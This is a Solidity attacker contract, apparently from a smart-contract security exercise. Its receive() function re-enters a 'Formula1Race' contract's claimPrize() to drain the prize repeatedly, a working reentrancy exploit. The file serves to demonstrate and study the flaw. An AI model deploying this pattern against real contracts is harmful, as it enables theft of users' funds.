// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.27;

import '../Formula1Race.sol';

// Uncomment this line to use console.log
// import "hardhat/console.sol";

contract Attacker {
    address public immutable f1Race;

    constructor(address _f1Race) {
        f1Race = _f1Race;
    }

    // or fallback()
    receive() external payable {
        if (msg.sender != f1Race) return;
        if (address(f1Race).balance < Formula1Race(payable(f1Race)).PRIZE()) return;
        Formula1Race(payable(f1Race)).claimPrize();
    }
}
